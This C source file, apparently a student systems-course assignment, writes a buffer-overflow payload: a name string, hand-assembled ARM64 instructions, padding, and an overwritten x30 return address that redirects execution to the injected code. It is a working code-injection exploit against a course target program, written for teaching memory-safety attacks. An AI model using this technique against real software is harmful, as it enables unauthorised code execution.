/*--------------------------------------------------------------------*/
/* createdataA.c                                                      */
/* Author: Vincent Liu, Rashmiya Hasan                                */
/*--------------------------------------------------------------------*/

#include <stdio.h>
#include "miniassembler.h"

int main() {
    FILE* psFile;
    unsigned long adrCode;
    unsigned long movCode;
    unsigned long storeCode;
    unsigned long branchCode;
    unsigned long targetAddr = 0x420064;
    int buffer;
    char name[] = "Vince & Rash";

    psFile = fopen("dataA", "w");

    fwrite(&name, sizeof(char), sizeof name, psFile);

    adrCode = MiniAssembler_adr(0, 0x420044, 0x420065);
    fwrite(&adrCode, sizeof(unsigned long), 1, psFile);

    movCode = MiniAssembler_mov(1, 'A');
    fwrite(&movCode, sizeof(unsigned long), 1, psFile);

    storeCode = MiniAssembler_strb(1, 0);
    fwrite(&storeCode, sizeof(unsigned long), 1, psFile);

    branchCode = MiniAssembler_b(0x40089c, 0x42007d);
    fwrite(&branchCode, sizeof(unsigned long), 1, psFile);

    for (buffer = 45; buffer < 48; buffer++) {
        fputc('A', psFile);
    }

    /*writes the new x30 address into the 48th byte*/
    fwrite(&targetAddr, sizeof(unsigned long), 1, psFile);

    fputc('\n', psFile);
    fclose(psFile);

    return 0;
}